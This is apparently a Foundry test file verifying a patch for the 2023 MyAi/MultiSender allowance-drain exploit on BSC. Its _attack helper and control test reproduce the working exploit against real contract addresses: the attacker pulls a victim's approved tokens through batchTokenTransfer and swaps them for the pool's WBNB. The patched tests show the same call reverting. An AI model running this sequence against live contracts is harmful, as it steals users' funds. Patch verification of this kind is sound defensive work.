// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the MyAi / MultiSender allowance drain, BSC, June 2023.
//
// The fix (patch/fix.diff): tokenTransfer() requires `_from == msg.sender` before it
// pulls tokens. A caller can still fan out their own approved balance, but can no
// longer spend another address's standing allowance to MultiSender.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/MultiSender.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-MyAi_exp -vv

interface IMultiSender {
    function batchTokenTransfer(
        address _from,
        address[] memory _address,
        uint256[] memory _amounts,
        address token,
        uint256 totalAmount,
        bool isToken
    ) external payable;
}

contract MyAiPatchTest is Test {
    IERC20 MyAi = IERC20(0x40d1E011669c0dc7Dc7c7Fb93E623d6A661Df5Ee);
    IERC20 WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IPancakeRouter PancakeRouter = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
    IMultiSender MultiSender = IMultiSender(0xDb103fd28Ca4B18115F5Ce908baaeed7E0f1f101);
    address Victim = 0x003B724f9e1fa7350A7723BB8313ACBDbE7188CB;
    address constant PAIR = 0x390d9078cb06f3cD4a17a39693b489446724a093;

    // Per-transfer size from the PoC, just under MyAi's max-tx cap. 100 of them.
    uint256 constant SLICE = 999_999_999_999_400;
    uint256 constant SLICES = 100;
    // WBNB the unpatched attack leaves on this contract. From the PoC trace.
    uint256 constant DRAINED_WBNB = 10_773_405_253_685_021_008;

    string constant PATCHED_RUNTIME = "patch/runtime/0xdb103fd28ca4b18115f5ce908baaeed7e0f1f101.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_554_344 - 1);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(MyAi), "MyAi");
        vm.label(address(MultiSender), "MultiSender");
        vm.label(Victim, "Victim");
        vm.label(PAIR, "MyAi/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(MultiSender), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _batch(address from, address[] memory recipients, uint256[] memory amounts, uint256 total) internal {
        MultiSender.batchTokenTransfer{value: 1 ether}(from, recipients, amounts, address(MyAi), total, true);
    }

    /// The DeFiHackLabs attack from test/MyAi_exp.sol: pull the victim's allowance, then dump it.
    function _attack() internal {
        MyAi.approve(address(PancakeRouter), type(uint256).max);
        MyAi.approve(address(MultiSender), type(uint256).max);

        address[] memory recipients = new address[](SLICES);
        uint256[] memory amounts = new uint256[](SLICES);
        for (uint256 i = 0; i < SLICES; i++) {
            recipients[i] = address(this);
            amounts[i] = SLICE;
        }
        _batch(Victim, recipients, amounts, SLICE * SLICES);
        for (uint256 i = 0; i < SLICES; i++) {
            _swapSlice();
        }
    }

    function _swapSlice() internal {
        address[] memory path = new address[](2);
        path[0] = address(MyAi);
        path[1] = address(WBNB);
        PancakeRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SLICE, 0, path, address(this), block.timestamp
        );
    }

    /// Control: the unpatched helper lets this contract spend the victim's MyAi and drain the pool.
    function test_vulnerable_allowanceDrain() public {
        uint256 victimBefore = MyAi.balanceOf(Victim);
        uint256 allowanceBefore = MyAi.allowance(Victim, address(MultiSender));
        uint256 wbnbBefore = WBNB.balanceOf(address(this));
        uint256 poolBefore = WBNB.balanceOf(PAIR);
        assertEq(wbnbBefore, 0, "attacker starts with no WBNB");
        assertGt(allowanceBefore, SLICE * SLICES, "victim has a standing allowance");
        assertGe(victimBefore, SLICE * SLICES, "victim holds the MyAi that gets pulled");

        _attack();

        emit log_named_decimal_uint("vulnerable: attacker WBNB", WBNB.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: victim MyAi left", MyAi.balanceOf(Victim), 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB left", WBNB.balanceOf(PAIR), 18);
        assertEq(WBNB.balanceOf(address(this)), DRAINED_WBNB, "attacker receives the pool's WBNB");
        assertLt(MyAi.balanceOf(Victim), victimBefore, "victim MyAi was pulled");
        assertLt(MyAi.allowance(Victim, address(MultiSender)), allowanceBefore, "victim allowance was spent");
        assertLt(WBNB.balanceOf(PAIR), poolBefore, "pair paid the swaps");
    }

    /// The patched contract: the same call reverts and the victim's MyAi, allowance, and pool stay put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = MyAi.balanceOf(Victim);
        uint256 allowanceBefore = MyAi.allowance(Victim, address(MultiSender));
        uint256 wbnbBefore = WBNB.balanceOf(address(this));
        uint256 poolBefore = WBNB.balanceOf(PAIR);
        assertEq(wbnbBefore, 0, "attacker starts with no WBNB");

        MyAi.approve(address(PancakeRouter), type(uint256).max);
        MyAi.approve(address(MultiSender), type(uint256).max);
        address[] memory recipients = new address[](SLICES);
        uint256[] memory amounts = new uint256[](SLICES);
        for (uint256 i = 0; i < SLICES; i++) {
            recipients[i] = address(this);
            amounts[i] = SLICE;
        }

        vm.expectRevert(bytes("unauthorized"));
        _batch(Victim, recipients, amounts, SLICE * SLICES);

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: victim MyAi", MyAi.balanceOf(Victim), 18);
        emit log_named_decimal_uint("patched: pool WBNB", WBNB.balanceOf(PAIR), 18);
        assertEq(WBNB.balanceOf(address(this)), wbnbBefore, "attacker gained no WBNB");
        assertEq(MyAi.balanceOf(address(this)), 0, "attacker received no MyAi");
        assertEq(MyAi.balanceOf(Victim), victimBefore, "victim MyAi untouched");
        assertEq(MyAi.allowance(Victim, address(MultiSender)), allowanceBefore, "victim allowance untouched");
        assertEq(WBNB.balanceOf(PAIR), poolBefore, "pair WBNB untouched");
    }

    /// An honest caller can still batch-send their own approved MyAi. A stranger cannot spend it for them.
    function test_patched_callerSendsOwnTokens() public {
        _applyPatch();
        uint256 amount = SLICE;
        uint256 victimBefore = MyAi.balanceOf(Victim);
        uint256 allowanceBefore = MyAi.allowance(Victim, address(MultiSender));
        uint256 poolBefore = WBNB.balanceOf(PAIR);
        assertGe(victimBefore, amount, "victim holds MyAi");
        assertGe(allowanceBefore, amount, "victim approved MultiSender");

        address stranger = makeAddr("stranger");
        vm.deal(stranger, 1 ether);
        address[] memory toStranger = new address[](1);
        uint256[] memory one = new uint256[](1);
        toStranger[0] = stranger;
        one[0] = amount;
        vm.prank(stranger);
        vm.expectRevert(bytes("unauthorized"));
        MultiSender.batchTokenTransfer{value: 1 ether}(Victim, toStranger, one, address(MyAi), amount, true);
        assertEq(MyAi.balanceOf(Victim), victimBefore, "stranger did not move the victim's MyAi");
        assertEq(MyAi.balanceOf(stranger), 0, "stranger received nothing");

        address bob = makeAddr("bob");
        address[] memory toBob = new address[](1);
        toBob[0] = bob;
        // The fee is paid in BNB by the caller; the victim's address holds none at the fork block.
        vm.deal(Victim, 1 ether);
        vm.prank(Victim);
        _batch(Victim, toBob, one, amount);

        uint256 received = MyAi.balanceOf(bob);
        emit log_named_decimal_uint("honest: bob MyAi", received, 18);
        emit log_named_decimal_uint("honest: victim MyAi left", MyAi.balanceOf(Victim), 18);
        assertGt(received, amount * 9 / 10, "bob received the batch, minus the token fee");
        assertLt(MyAi.balanceOf(Victim), victimBefore, "victim's own balance decreased");
        assertLt(MyAi.allowance(Victim, address(MultiSender)), allowanceBefore, "victim's own allowance was spent");
        assertEq(WBNB.balanceOf(PAIR), poolBefore, "the pool was not touched");
    }

    receive() external payable {}
}
